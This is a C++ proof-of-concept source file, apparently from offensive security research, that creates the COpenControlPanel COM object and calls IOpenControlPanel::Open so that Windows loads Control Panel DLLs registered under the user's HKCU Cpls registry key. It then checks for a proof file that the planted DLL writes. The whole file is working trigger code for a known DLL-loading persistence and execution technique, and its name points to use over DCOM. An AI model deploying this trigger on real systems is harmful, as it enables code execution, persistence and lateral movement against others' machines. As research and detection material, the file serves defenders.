/*
 * CPL DCOM Trigger - Local Test (Proper COM Interface Call)
 * 
 * This program properly calls IOpenControlPanel::Open() using the correct
 * COM interface, not relying on IDispatch/late binding.
 * 
 * Compile with MinGW (on Linux for Windows):
 *   x86_64-w64-mingw32-g++ -o test_cpl_trigger.exe test_cpl_trigger.cpp -lole32 -loleaut32 -static
 */

#include <windows.h>
#include <objbase.h>
#include <stdio.h>

// Define IOpenControlPanel interface manually since we need to call it directly
// IID: {D11AD862-66DE-4DF4-BF6C-1F5621996AF1}

// First, define the GUID
static const GUID IID_IOpenControlPanel = 
    { 0xD11AD862, 0x66DE, 0x4DF4, { 0xBF, 0x6C, 0x1F, 0x56, 0x21, 0x99, 0x6A, 0xF1 } };

// CLSID for COpenControlPanel: {06622D85-6856-4460-8DE1-A81921B41C4B}
static const GUID CLSID_OpenControlPanel = 
    { 0x06622D85, 0x6856, 0x4460, { 0x8D, 0xE1, 0xA8, 0x19, 0x21, 0xB4, 0x1C, 0x4B } };

// Define the interface structure with vtable
// IOpenControlPanel inherits from IUnknown
// Methods in order:
//   [0] QueryInterface
//   [1] AddRef
//   [2] Release
//   [3] Open          - HRESULT Open([in] LPCWSTR pszName, [in] LPCWSTR pszPage, [in] IUnknown* punkSite)
//   [4] GetPath       - HRESULT GetPath([in] LPCWSTR pszName, [out] LPWSTR pszPath, [in] UINT cchPath)
//   [5] GetCurrentView - HRESULT GetCurrentView([out] CPVIEW* pView)

// We'll define a minimal interface class
class IOpenControlPanel : public IUnknown {
public:
    virtual HRESULT STDMETHODCALLTYPE Open(
        LPCWSTR pszName,
        LPCWSTR pszPage,
        IUnknown* punkSite) = 0;
    
    virtual HRESULT STDMETHODCALLTYPE GetPath(
        LPCWSTR pszName,
        LPWSTR pszPath,
        UINT cchPath) = 0;
    
    virtual HRESULT STDMETHODCALLTYPE GetCurrentView(
        int* pView) = 0;  // CPVIEW is an enum, using int
};

void PrintHR(const char* msg, HRESULT hr) {
    printf("%s: 0x%08lX", msg, hr);
    if (SUCCEEDED(hr)) {
        printf(" (Success)\n");
    } else {
        printf(" (Failed)\n");
        
        char* errorText = NULL;
        FormatMessageA(
            FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_ALLOCATE_BUFFER,
            NULL,
            hr,
            0,
            (LPSTR)&errorText,
            0,
            NULL
        );
        if (errorText) {
            printf("    -> %s", errorText);
            LocalFree(errorText);
        }
    }
}

int main() {
    printf("================================================================\n");
    printf("  CPL DCOM Trigger - Local COM Test\n");
    printf("================================================================\n\n");
    
    printf("[*] CLSID: {06622D85-6856-4460-8DE1-A81921B41C4B}\n");
    printf("[*] IID:   {D11AD862-66DE-4DF4-BF6C-1F5621996AF1}\n\n");
    
    HRESULT hr;
    
    // Initialize COM
    printf("[*] Initializing COM (COINIT_MULTITHREADED)...\n");
    hr = CoInitializeEx(NULL, COINIT_MULTITHREADED);
    if (FAILED(hr)) {
        PrintHR("[-] CoInitializeEx failed", hr);
        return 1;
    }
    printf("[+] COM initialized\n\n");
    
    // Create instance of COpenControlPanel with IOpenControlPanel interface
    printf("[*] Creating COpenControlPanel instance...\n");
    printf("    Requesting IOpenControlPanel interface directly...\n");
    
    IOpenControlPanel* pCP = NULL;
    hr = CoCreateInstance(
        CLSID_OpenControlPanel,
        NULL,
        CLSCTX_ALL,  // Try all contexts
        IID_IOpenControlPanel,
        (void**)&pCP
    );
    
    if (FAILED(hr)) {
        PrintHR("[-] CoCreateInstance failed", hr);
        CoUninitialize();
        return 1;
    }
    printf("[+] Got IOpenControlPanel interface pointer: %p\n\n", pCP);
    
    // Call Open() method
    printf("[*] Calling IOpenControlPanel::Open(L\"x\", NULL, NULL)...\n");
    printf("    This should trigger loading of all registered CPL DLLs...\n");
    
    hr = pCP->Open(L"x", NULL, NULL);
    PrintHR("[*] Open() returned", hr);
    
    // Note: According to research, even if Open() returns an error,
    // the DLLs should still be loaded
    if (FAILED(hr)) {
        printf("    (Error is often expected - DLL may still have loaded)\n");
    }
    
    printf("\n[*] Waiting 2 seconds for DLL to load...\n");
    Sleep(2000);
    
    // Check for proof file
    printf("\n[*] Checking for proof file...\n");
    const char* proofFile = "C:\\Windows\\Temp\\cpl_triggered.txt";
    
    HANDLE hFile = CreateFileA(
        proofFile,
        GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );
    
    if (hFile != INVALID_HANDLE_VALUE) {
        printf("\n================================================================\n");
        printf("  SUCCESS! Proof file found!\n");
        printf("================================================================\n\n");
        
        char buffer[4096] = {0};
        DWORD bytesRead;
        if (ReadFile(hFile, buffer, sizeof(buffer) - 1, &bytesRead, NULL)) {
            printf("--- Proof File Contents ---\n");
            printf("%s", buffer);
            printf("--- End ---\n");
        }
        CloseHandle(hFile);
    } else {
        printf("\n================================================================\n");
        printf("  FAILED - Proof file not found\n");
        printf("================================================================\n\n");
        printf("Troubleshooting:\n");
        printf("  1. Ensure DLL is registered in HKCU\\...\\Control Panel\\Cpls\n");
        printf("  2. Verify DLL has CPLApplet export (or at least DllMain)\n");
        printf("  3. Check Event Viewer for DLL load errors\n");
        printf("  4. Try: control.exe (open Control Panel manually)\n");
    }
    
    // Cleanup
    printf("\n[*] Releasing COM object...\n");
    pCP->Release();
    
    printf("[*] Uninitializing COM...\n");
    CoUninitialize();
    
    printf("[+] Done.\n");
    return 0;
}
